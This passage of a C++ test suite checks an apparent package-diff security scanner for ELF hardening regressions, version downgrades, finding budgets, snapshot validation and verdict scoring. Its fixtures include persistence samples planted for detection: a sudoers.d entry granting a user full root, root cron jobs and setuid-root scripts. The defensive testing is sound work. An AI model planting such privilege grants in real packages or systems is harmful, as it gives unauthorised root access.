    CHECK(f->finding.artifact_sha256 == *c.manifest.entries[0].sha256);
    CHECK(f->finding.evidence.find(b.manifest.entries[0].sha256->to_hex()) != std::string::npos);
  }
  SECTION("a missing PT_GNU_STACK alone is reported with medium confidence") {
    summary_for(c, "./usr/bin/hello").weaknesses = bit(ElfWeakness::NoGnuStack);
    const diff::DiffResult result1 = diff::compare(b, c);

    const auto* f = find(result1, diff::kRuleDiffElfRegression);
    REQUIRE(f != nullptr);
    CHECK(f->finding.severity == Severity::High);
    CHECK(f->finding.confidence == Confidence::Medium);
  }
  SECTION("NX already lost in the baseline is not a regression") {
    summary_for(b, "./usr/bin/hello").weaknesses = bit(ElfWeakness::NoGnuStack);
    summary_for(c, "./usr/bin/hello").weaknesses = bit(ElfWeakness::ExecutableStack);
    CHECK(find(diff::compare(b, c), diff::kRuleDiffElfRegression) == nullptr);
  }
  SECTION("RELRO lost is medium, high when the member is privileged") {
    summary_for(c, "./usr/bin/hello").weaknesses = bit(ElfWeakness::NoRelro);
    const diff::DiffResult result2 = diff::compare(b, c);

    const auto* f = find(result2, diff::kRuleDiffElfRegression);
    REQUIRE(f != nullptr);
    CHECK(f->finding.severity == Severity::Medium);
    c.manifest.entries[0].mode = 04755;
    const diff::DiffResult r = diff::compare(b, c);
    const auto* g = find(r, diff::kRuleDiffElfRegression);
    REQUIRE(g != nullptr);
    CHECK(g->finding.severity == Severity::High);
    CHECK(g->finding.evidence.find("privileged (setuid root)") != std::string::npos);
    CHECK(r.surface.elf_regressions.items[0].privileged);
  }
  SECTION("BIND_NOW is compared only when the baseline was privileged") {
    c.manifest.entries[0].mode = 04755;
    summary_for(c, "./usr/bin/hello").weaknesses = bit(ElfWeakness::NoBindNow);
    CHECK(find(diff::compare(b, c), diff::kRuleDiffElfRegression) == nullptr);
    b.manifest.entries[0].mode = 04755;
    const diff::DiffResult result3 = diff::compare(b, c);

    const auto* f = find(result3, diff::kRuleDiffElfRegression);
    REQUIRE(f != nullptr);
    CHECK(f->finding.severity == Severity::High);  // medium, raised for the privilege
    CHECK(f->finding.evidence.find("BIND_NOW") != std::string::npos);
  }
  SECTION("a userland object that stops being one") {
    auto& rec = summary_for(c, "./usr/bin/hello");
    rec.kind = ElfObjectKind::StaticImage;
    rec.userland = false;
    const diff::DiffResult result4 = diff::compare(b, c);

    const auto* f = find(result4, diff::kRuleDiffElfRegression);
    REQUIRE(f != nullptr);
    CHECK(f->finding.severity == Severity::Medium);
    CHECK(f->finding.confidence == Confidence::Medium);
    CHECK(f->finding.evidence.find("hardening rules no longer apply") != std::string::npos);
  }
  SECTION("a dangerous search path appears") {
    summary_for(c, "./usr/bin/hello").weaknesses = bit(ElfWeakness::DangerousSearchPath);
    const diff::DiffResult result5 = diff::compare(b, c);

    const auto* f = find(result5, diff::kRuleDiffElfRegression);
    REQUIRE(f != nullptr);
    CHECK(f->finding.severity == Severity::High);
  }
}

TEST_CASE("Metadata, relations, identity and version order", "[diff][metadata]") {
  test::Phase4Manifest bm;
  test::Phase4Manifest cm;
  diff::PackageSnapshot b = snapshot(bm, old_artifact(), "1.0-1");
  diff::PackageSnapshot c = snapshot(cm, new_artifact(), "2.0-1");
  using ingestion::PackageRelation;
  using ingestion::RelationField;
  b.manifest.metadata.relations = {PackageRelation{RelationField::Depends, "libc6 (>= 2.34)"},
                                   PackageRelation{RelationField::Recommends, "curl"}};
  c.manifest.metadata.relations = {PackageRelation{RelationField::Depends, "libc6 (>= 2.36)"},
                                   PackageRelation{RelationField::Depends, "zlib1g"},
                                   PackageRelation{RelationField::Recommends, "curl"},
                                   PackageRelation{RelationField::PreDepends, "dpkg (>= 1.20)"}};
  SECTION("an upgrade") {
    const diff::DiffResult r = diff::compare(b, c);
    CHECK(r.metadata.order == VersionOrder::Newer);
    CHECK(r.metadata.baseline_version == "1.0-1");
    CHECK(r.metadata.candidate_version == "2.0-1");
    REQUIRE(r.metadata.relations.size() == 2);
    CHECK(r.metadata.relations[0].field == RelationField::Depends);
    CHECK(r.metadata.relations[0].added == std::vector<std::string>{"libc6 (>= 2.36)", "zlib1g"});
    CHECK(r.metadata.relations[0].removed == std::vector<std::string>{"libc6 (>= 2.34)"});
    CHECK(r.metadata.relations[1].field == RelationField::PreDepends);
    CHECK(find(r, diff::kRuleDiffVersion) == nullptr);
    CHECK(find(r, diff::kRuleDiffIdentity) == nullptr);
  }
  SECTION("a downgrade") {
    c.manifest.metadata.version = "0.9-1";
    const diff::DiffResult result6 = diff::compare(b, c);

    const auto* f = find(result6, diff::kRuleDiffVersion);
    REQUIRE(f != nullptr);
    CHECK(f->finding.severity == Severity::Medium);
    CHECK(f->finding.evidence.starts_with("downgrade: version 1.0-1 -> 0.9-1"));
    CHECK(f->finding.artifact_sha256 == new_artifact());
  }
  SECTION("the same version with other members") {
    c.manifest.metadata.version = "1.0-1";
    const diff::DiffResult result7 = diff::compare(b, c);

    const auto* f = find(result7, diff::kRuleDiffVersion);
    REQUIRE(f != nullptr);
    CHECK(f->finding.severity == Severity::Medium);
    CHECK(f->finding.evidence.find("with different content") != std::string::npos);
  }
  SECTION("the same version repackaged") {
    c.manifest.metadata = b.manifest.metadata;
    const diff::DiffResult result8 = diff::compare(b, c);

    const auto* f = find(result8, diff::kRuleDiffVersion);
    REQUIRE(f != nullptr);
    CHECK(f->finding.severity == Severity::Low);
    CHECK(f->finding.evidence.find("repackaged") != std::string::npos);
  }
  SECTION("another package") {
    c.manifest.metadata.name = "other";
    c.manifest.metadata.architecture = "arm64";
    const diff::DiffResult result9 = diff::compare(b, c);

    const auto* f = find(result9, diff::kRuleDiffIdentity);
    REQUIRE(f != nullptr);
    CHECK(f->finding.severity == Severity::Medium);
    CHECK(f->finding.evidence.find("package name 'packguard-fixture' -> 'other'") !=
          std::string::npos);
    CHECK(f->finding.evidence.find("architecture 'amd64' -> 'arm64'") != std::string::npos);
  }
  SECTION("unknown versions are no finding") {
    c.manifest.metadata.version = "not:a:version";
    const diff::DiffResult r = diff::compare(b, c);
    CHECK(r.metadata.order == VersionOrder::Unknown);
    CHECK(find(r, diff::kRuleDiffVersion) == nullptr);
  }
}

TEST_CASE("Diff findings stay within their own budget", "[diff][budget]") {
  STATIC_REQUIRE(diff::kDiffRuleCount * diff::kMaxDiffFindingsPerRule <= diff::kMaxDiffFindings);
  test::Phase4Manifest bm;
  test::Phase4Manifest cm;
  for (int i = 0; i < 400; ++i) {
    cm.file("./etc/cron.d/job" + std::to_string(i), "* * * * * root true " + std::to_string(i));
  }
  cm.file("./etc/sudoers.d/late", "x ALL=(ALL) ALL\n");  // medium, arrives last
  const diff::DiffResult r = diff::compare(snapshot(bm, old_artifact(), "1.0-1"),
                                           snapshot(cm, new_artifact(), "2.0-1"));
  const std::size_t kept = count(r, diff::kRuleDiffPersistence, DeltaKind::Added);
  CHECK(kept == diff::kMaxDiffFindingsPerRule);
  CHECK(r.diff_findings_omitted == 401 - diff::kMaxDiffFindingsPerRule);
  // The most severe occurrence survives the cap.
  bool sudo = false;
  for (const auto& d : r.findings) {
    sudo = sudo || d.finding.artifact_path == "data/etc/sudoers.d/late";
  }
  CHECK(sudo);
  CHECK(r.surface.persistence.total() == 401);
}

TEST_CASE("The attack-surface lists are bounded", "[diff][budget]") {
  test::Phase4Manifest bm;
  test::Phase4Manifest cm;
  for (std::size_t i = 0; i < diff::kMaxSurfaceItems + 5; ++i) {
    cm.file("./usr/bin/s" + std::to_string(i), "#!/bin/sh\n", 04755);
  }
  const diff::DiffResult r = diff::compare(snapshot(bm, old_artifact(), "1.0-1"),
                                           snapshot(cm, new_artifact(), "2.0-1"));
  CHECK(r.surface.privileged.items.size() == diff::kMaxSurfaceItems);
  CHECK(r.surface.privileged.omitted == 5);
}

// --- Snapshot validation ------------------------------------------------------------------

TEST_CASE("Snapshots are re-validated in the supervisor", "[diff][validate]") {
  const std::uint64_t limit = rules::Limits{}.max_extracted_bytes;
  diff::PackageSnapshot s = test::minimal_snapshot(PackageFormat::Deb, new_artifact());
  REQUIRE(diff::validate_snapshot(s, new_artifact(), limit).has_value());

  SECTION("another artifact") {
    CHECK_FALSE(diff::validate_snapshot(s, old_artifact(), limit).has_value());
  }
  SECTION("an invalid manifest") {
    s.manifest.members.clear();
    CHECK_FALSE(diff::validate_snapshot(s, new_artifact(), limit).has_value());
  }
  SECTION("a PKGBUILD directory") {
    diff::PackageSnapshot p;
    p.manifest.format = PackageFormat::Pkgbuild;
    p.manifest.artifact_name = "build";
    p.manifest.artifact_sha256 = new_artifact();
    REQUIRE(ingestion::validate_manifest(p.manifest, limit).has_value());
    CHECK_FALSE(diff::validate_snapshot(p, new_artifact(), limit).has_value());
  }
  SECTION("a diff finding from a package analysis") {
    s.findings.push_back(finding_at("DIFF-ELF-001", Category::Diff, Severity::High, "x", "e",
                                    new_artifact()));
    CHECK_FALSE(diff::validate_snapshot(s, new_artifact(), limit).has_value());
  }
  SECTION("an invalid finding") {
    s.findings.push_back(finding_at("bad id", Category::Script, Severity::High, "x", "e",
                                    new_artifact()));
    CHECK_FALSE(diff::validate_snapshot(s, new_artifact(), limit).has_value());
  }

  test::Phase4Manifest b;
  b.in(EntryStream::DebControl).file("./postinst", "#!/bin/sh\n", 0755);
  b.in(EntryStream::DebData).file("./usr/bin/hello", corpus::minimal_elf(), 0755);
  diff::PackageSnapshot full = snapshot(b, new_artifact(), "1.0-1");
  full.manifest.members = test::minimal_manifest(PackageFormat::Deb, new_artifact()).members;
  full.manifest.deb_format_version = "2.0";
  REQUIRE(diff::validate_snapshot(full, new_artifact(), limit).has_value());
  SECTION("a script that was not analysed") {
    full.script_coverage[0].status = analyzers::CoverageStatus::Unanalyzable;
    full.script_coverage[0].detail = "not supported";
    CHECK_FALSE(diff::validate_snapshot(full, new_artifact(), limit).has_value());
  }
  SECTION("a missing coverage record") {
    full.script_coverage.clear();
    CHECK_FALSE(diff::validate_snapshot(full, new_artifact(), limit).has_value());
  }
  SECTION("a missing ELF summary") {
    full.elf_summaries.clear();
    CHECK_FALSE(diff::validate_snapshot(full, new_artifact(), limit).has_value());
  }
  SECTION("an inconsistent ELF summary") {
    full.elf_summaries[0].weaknesses = bit(ElfWeakness::NoPie);  // a PIE without PIE
    CHECK_FALSE(diff::validate_snapshot(full, new_artifact(), limit).has_value());
  }
}

TEST_CASE("ELF summary records are checked for consistency", "[diff][elf][validate]") {
  test::Phase4Manifest b;
  b.file("./usr/bin/hello", corpus::minimal_elf(), 0755);
  b.file("./usr/bin/suid", corpus::minimal_elf(), 04755);
  b.file("./usr/share/doc/x", "text");
  const ingestion::PackageManifest& m = b.done();
  const auto& plain = m.entries[0];
  const auto& suid = m.entries[1];
  using analyzers::elf_summary_problem;
  CHECK_FALSE(elf_summary_problem(elf_record(0, ElfObjectKind::PieExecutable), plain).has_value());
  CHECK_FALSE(elf_summary_problem(elf_record(0, ElfObjectKind::Executable,
                                             bit(ElfWeakness::NoPie) |
                                                 bit(ElfWeakness::ExecutableStack)),
                                  plain)
                  .has_value());
  CHECK_FALSE(
      elf_summary_problem(elf_record(1, ElfObjectKind::PieExecutable, bit(ElfWeakness::NoBindNow)),
                          suid)
          .has_value());
  CHECK_FALSE(elf_summary_problem(elf_record(0, ElfObjectKind::Malformed,
                                             bit(ElfWeakness::Malformed)),
                                  plain)
                  .has_value());
  CHECK_FALSE(elf_summary_problem(elf_record(0, ElfObjectKind::StaticImage,
                                             bit(ElfWeakness::Packed)),
                                  plain)
                  .has_value());
  // Combinations the analyzer never produces.
  auto userland_mismatch = elf_record(0, ElfObjectKind::PieExecutable);
  userland_mismatch.userland = false;
  CHECK(elf_summary_problem(userland_mismatch, plain).has_value());
  CHECK(elf_summary_problem(elf_record(0, ElfObjectKind::PieExecutable, bit(ElfWeakness::NoPie)),
                            plain)
            .has_value());
  CHECK(elf_summary_problem(
            elf_record(0, ElfObjectKind::PieExecutable, bit(ElfWeakness::NoBindNow)), plain)
            .has_value());
  CHECK(elf_summary_problem(elf_record(0, ElfObjectKind::StaticImage, bit(ElfWeakness::NoRelro)),
                            plain)
            .has_value());
  CHECK(elf_summary_problem(elf_record(0, ElfObjectKind::Malformed), plain).has_value());
  CHECK(elf_summary_problem(
            elf_record(0, ElfObjectKind::Malformed,
                       bit(ElfWeakness::Malformed) | bit(ElfWeakness::Packed)),
            plain)
            .has_value());
  CHECK(elf_summary_problem(elf_record(0, ElfObjectKind::Relocatable, bit(ElfWeakness::Packed)),
                            plain)
            .has_value());
  CHECK(elf_summary_problem(elf_record(0, ElfObjectKind::PieExecutable, 1U << 20U), plain)
            .has_value());
  auto go_static = elf_record(0, ElfObjectKind::DebugInfo);
  go_static.go = true;
  CHECK(elf_summary_problem(go_static, plain).has_value());
  CHECK(elf_summary_problem(elf_record(2, ElfObjectKind::PieExecutable), m.entries[2]).has_value());
}

TEST_CASE("ELF weakness bits mirror the summary strings", "[diff][elf]") {
  for (std::size_t i = 0; i < analyzers::kElfWeaknessCount; ++i) {
    const auto w = static_cast<ElfWeakness>(1U << i);
    analyzers::ElfSummary s;
    s.add(w);
    REQUIRE(s.weaknesses.size() == 1);
    CHECK(s.weaknesses[0] == analyzers::to_string(w));
    CHECK(s.weakness_bits == bit(w));
    const auto r = analyzers::to_record(7, s);
    CHECK(r.entry_index == 7);
    CHECK(r.weaknesses == bit(w));
  }
  CHECK(analyzers::elf_weakness_names(bit(ElfWeakness::NoPie) | bit(ElfWeakness::Packed)) ==
        std::vector<std::string_view>{"packed", "no PIE"});
  CHECK(analyzers::elf_weakness_names(0).empty());
}

// --- Diff assessment ----------------------------------------------------------------------

TEST_CASE("Only added and escalated findings decide a diff's verdict and exit code",
          "[diff][scorer]") {
  const Sha256Digest d = digest_of("member");
  const auto df = [&](std::string rule, Severity s, DeltaKind kind) {
    rules::DeltaFinding x;
    x.finding = finding_at(std::move(rule), Category::Script, s, "control/postinst", "e", d);
    x.delta.kind = kind;
    if (kind == DeltaKind::Escalated || kind == DeltaKind::Unchanged) {
      x.delta.baseline_severity = Severity::Medium;
    }
    return x;
  };
  rules::Policy policy;
  rules::ScoringOptions candidate;
  candidate.package_name = "demo";
  rules::ScoringOptions baseline;
  baseline.package_name = "demo";

  SECTION("pre-existing and resolved findings never count") {
    auto a = rules::assess_diff({df("R-UNCHANGED", Severity::Critical, DeltaKind::Unchanged),
                                 df("R-RESOLVED", Severity::Critical, DeltaKind::Resolved),
                                 df("R-LOW", Severity::Low, DeltaKind::Added)},
                                policy, candidate, baseline);
    REQUIRE(a.has_value());
    CHECK(a->exit_code == ExitCode::Clean);
    CHECK(a->verdict == rules::Verdict::Allow);
    CHECK(a->max_severity == Severity::Low);
    CHECK(a->risk_score == 2);
    CHECK(a->counts.of(Severity::Critical) == 0);
    CHECK(a->findings.size() == 3);
    // Order: counted, unchanged, resolved.
    CHECK(a->findings[0].finding.rule_id == "R-LOW");
    CHECK(a->findings[1].finding.rule_id == "R-UNCHANGED");
    CHECK(a->findings[2].finding.rule_id == "R-RESOLVED");
    const rules::DeltaCounts c = rules::count_deltas(*a);
    CHECK(c == rules::DeltaCounts{1, 0, 1, 1, 0});
  }
  SECTION("escalations count with their new severity") {
    auto a = rules::assess_diff({df("R-ESC", Severity::High, DeltaKind::Escalated)}, policy,
                                candidate, baseline);
    REQUIRE(a.has_value());
    CHECK(a->exit_code == ExitCode::High);
    CHECK(a->verdict == rules::Verdict::Block);
    CHECK(a->prompt_escalated);
    CHECK(a->findings[0].counted());
  }
  SECTION("allow-listed introductions are suppressed and do not count") {
    policy.allowlist.push_back(rules::AllowlistEntry{"R-ADDED", d, std::string("demo"), "ok"});
    auto a = rules::assess_diff({df("R-ADDED", Severity::Critical, DeltaKind::Added),
                                 df("R-MEDIUM", Severity::Medium, DeltaKind::Added)},
                                policy, candidate, baseline);
    REQUIRE(a.has_value());
    CHECK(a->exit_code == ExitCode::Medium);
    CHECK(a->counts.suppressed == 1);
    CHECK(a->findings.back().suppressed());
    CHECK(rules::count_deltas(*a).suppressed == 1);
  }
  SECTION("resolved findings are matched with the baseline's package name") {
    policy.allowlist.push_back(rules::AllowlistEntry{"R-RESOLVED", d, std::string("old-name"), "ok"});
    baseline.package_name = "old-name";
    auto a = rules::assess_diff({df("R-RESOLVED", Severity::High, DeltaKind::Resolved)}, policy,
                                candidate, baseline);
    REQUIRE(a.has_value());
    CHECK(a->findings[0].suppressed());
  }
  SECTION("invalid input fails closed") {
    auto bad = df("bad id", Severity::High, DeltaKind::Added);
    CHECK_FALSE(rules::assess_diff({bad}, policy, candidate, baseline).has_value());
    candidate.package_name = "Bad Name";
    CHECK_FALSE(rules::assess_diff({}, policy, candidate, baseline).has_value());
  }
  SECTION("interactive runs keep the prompt") {
    candidate.interactive = true;
    auto a = rules::assess_diff({df("R-ESC", Severity::High, DeltaKind::Added)}, policy, candidate,
                                baseline);
    REQUIRE(a.has_value());
    CHECK(a->verdict == rules::Verdict::Prompt);
  }
}

TEST_CASE("Diff rule identifiers are reserved", "[diff][rules]") {
  const auto ids = rules::builtin_diff_rule_ids();
  for (const std::string_view id : {diff::kRuleDiffElfRegression, diff::kRuleDiffPersistence,
                                    diff::kRuleDiffScript, diff::kRuleDiffIdentity,
                                    diff::kRuleDiffVersion}) {
    INFO(id);
    CHECK(std::find(ids.begin(), ids.end(), id) != ids.end());
    rules::RulePack pack;
    pack.sources = {"test.toml"};
    rules::ScriptRule rule;
    rule.id = std::string(id);
    rule.title = "reuse";
    rule.rationale = "test";
    rule.on = rules::MatchOn::String;
    rule.contains = {"x"};
    pack.rules.push_back(rule);
    auto r = rules::validate_rule_pack(pack);
    REQUIRE_FALSE(r.has_value());
    CHECK(r.error().message.find("reserved") != std::string::npos);
  }
  CHECK(ids.size() == diff::kDiffRuleCount);
}
